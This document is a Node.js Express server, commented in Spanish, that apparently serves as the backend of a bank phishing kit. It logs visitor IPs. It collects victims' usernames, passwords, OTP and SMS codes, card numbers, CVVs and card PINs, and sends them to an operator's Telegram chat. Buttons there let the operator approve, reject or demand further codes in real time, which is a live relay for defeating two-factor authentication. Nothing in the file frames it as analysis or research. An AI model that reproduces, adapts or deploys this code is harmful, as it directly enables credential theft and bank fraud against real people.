const express = require('express');
const cors = require('cors');
const fetch = require('node-fetch');

const app = express();
app.use(cors());
app.use(express.json());

// Bot 1: sucursal / OTP / tarjeta
const TELEGRAM_TOKEN = process.env.TELEGRAM_TOKEN;
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;

// Bot 2: avisos de nuevo ingreso al index
const TELEGRAM_TOKEN_VISITAS = process.env.TELEGRAM_TOKEN_VISITAS;
const TELEGRAM_CHAT_ID_VISITAS = process.env.TELEGRAM_CHAT_ID_VISITAS;

const PUBLIC_URL = (process.env.PUBLIC_URL || process.env.RENDER_EXTERNAL_URL || '').replace(/\/$/, '');

const solicitudes = new Map();

async function registrarWebhook() {
    if (!TELEGRAM_TOKEN) return console.warn('⚠️ TELEGRAM_TOKEN no definido');
    if (!PUBLIC_URL) return console.warn('⚠️ PUBLIC_URL no detectada');

    const webhookUrl = `${PUBLIC_URL}/api/telegram-webhook`;
    try {
        const res = await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/setWebhook`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ url: webhookUrl })
        });
        const data = await res.json();
        console.log(data.ok ? `✅ Webhook registrado: ${webhookUrl}` : `❌ Error webhook: ${data.description}`);
    } catch (err) {
        console.error('❌ Error red webhook:', err.message);
    }
}

// 1. Aviso de nuevo ingreso al index (usa el Bot 2)
app.post('/api/visita', async (req, res) => {
    try {
        if (!TELEGRAM_TOKEN_VISITAS || !TELEGRAM_CHAT_ID_VISITAS) {
            console.warn('⚠️ Variables del bot de visitas no definidas');
            return res.json({ ok: false });
        }

        const ip = (req.headers['x-forwarded-for'] || req.socket.remoteAddress || '').split(',')[0].trim();
        const texto = `🔔 *Nuevo ingreso*\n🌐 *IP:* \`${ip}\``;

        await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN_VISITAS}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID_VISITAS,
                text: texto,
                parse_mode: 'Markdown'
            })
        });

        res.json({ ok: true });
    } catch (err) {
        console.error('Error en /api/visita:', err);
        res.status(500).json({ ok: false });
    }
});

// 2. Solicitudes de sucursal, OTP, SMS y tarjeta (usa el Bot 1)
app.post('/api/solicitud', async (req, res) => {
    try {
        const { tipo, documento, clave, ultimos4, titular, numeroTarjeta, padreId } = req.body;
        const id = Date.now().toString();

        let usuarioFinal = documento;
        if (!usuarioFinal && padreId && solicitudes.has(padreId)) {
            usuarioFinal = solicitudes.get(padreId).usuario;
        }
        if (!usuarioFinal) usuarioFinal = 'No definido';

        solicitudes.set(id, { estado: 'pendiente', tipo, usuario: usuarioFinal });

        let tipoLabel = 'Clave Segura';
        if (tipo === 'tarjeta') tipoLabel = 'Tarjeta Débito';
        else if (tipo === 'otp_app') tipoLabel = 'Código App (clave.html)';
        else if (tipo === 'otp_sms') tipoLabel = 'Código SMS (codigo.html)';
        else if (tipo === 'cc_tarjeta') tipoLabel = 'Datos Tarjeta (cc.html)';

        let texto = `🔔 *Nueva Solicitud de Ingreso*\n\n` +
                    `🆔 *ID:* \`${id}\`\n` +
                    `👤 *Usuario:* ${usuarioFinal}\n` +
                    `📌 *Tipo:* ${tipoLabel}\n`;

        if (tipo === 'cc_tarjeta') {
            texto += `💳 *Número Tarjeta:* \`${numeroTarjeta || 'No definido'}\`\n` +
                     `👤 *Titular:* ${titular || 'No definido'}\n` +
                     `🔐 *CVV:* \`${clave ? clave.replace('CVV: ', '') : 'No definido'}\`\n`;
        } else if (tipo === 'tarjeta') {
            texto += `🔑 *Clave Tarjeta:* \`${clave}\`\n` +
                     `💳 *Últimos 4 dígitos:* \`${ultimos4}\`\n`;
        } else {
            texto += `🔑 *Código/Clave:* \`${clave}\`\n`;
        }

        let keyboard;
        if (tipo === 'cc_tarjeta') {
            keyboard = {
                inline_keyboard: [
                    [
                        { text: "✅ Aprobar", callback_data: `aceptar:${id}` },
                        { text: "❌ Rechazar", callback_data: `rechazar:${id}` }
                    ],
                    [
                        { text: "🔐 OTP", callback_data: `otp:${id}` },
                        { text: "📱 SMS", callback_data: `sms:${id}` }
                    ]
                ]
            };
        } else {
            keyboard = {
                inline_keyboard: [
                    [
                        { text: "✅ Aprobar", callback_data: `aceptar:${id}` },
                        { text: "❌ Rechazar", callback_data: `rechazar:${id}` }
                    ],
                    [
                        { text: "📱 SMS (Pedir OTP)", callback_data: `sms:${id}` },
                        { text: "⚠️ Error User", callback_data: `user_error:${id}` }
                    ],
                    [
                        { text: "🪪 CC", callback_data: `cc:${id}` }
                    ]
                ]
            };
        }

        await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: texto,
                parse_mode: 'Markdown',
                reply_markup: keyboard
            })
        });

        res.json({ id });
    } catch (err) {
        console.error(err);
        res.status(500).json({ error: 'Error interno' });
    }
});

app.get('/api/estado/:id', (req, res) => {
    const solicitud = solicitudes.get(req.params.id);
    if (!solicitud) return res.status(404).json({ estado: 'no_encontrado' });
    res.json({ estado: solicitud.estado });
});

app.post('/api/telegram-webhook', async (req, res) => {
    try {
        const callback = req.body.callback_query;
        if (!callback) return res.sendStatus(200);

        const [accion, id] = (callback.data || '').split(':');
        const solicitud = solicitudes.get(id);
        if (!solicitud) return res.sendStatus(200);

        if (accion === 'aceptar') solicitud.estado = 'aceptado';
        else if (accion === 'rechazar') solicitud.estado = 'rechazado';
        else if (accion === 'sms') solicitud.estado = 'sms';
        else if (accion === 'otp') solicitud.estado = 'otp';
        else if (accion === 'user_error') solicitud.estado = 'user_error';
        else if (accion === 'cc') solicitud.estado = 'cc';

        await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/answerCallbackQuery`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                callback_query_id: callback.id,
                text: `Acción: ${solicitud.estado}`
            })
        });

        await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/editMessageReplyMarkup`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: callback.message.chat.id,
                message_id: callback.message.message_id,
                reply_markup: { inline_keyboard: [] }
            })
        });

        res.sendStatus(200);
    } catch (err) {
        console.error(err);
        res.sendStatus(200);
    }
});

app.get('/', (req, res) => res.send('Backend activo'));

const PORT = process.env.PORT || 3000;
app.listen(PORT, async () => {
    console.log(`🚀 Servidor en puerto ${PORT}`);
    await registrarWebhook();
});
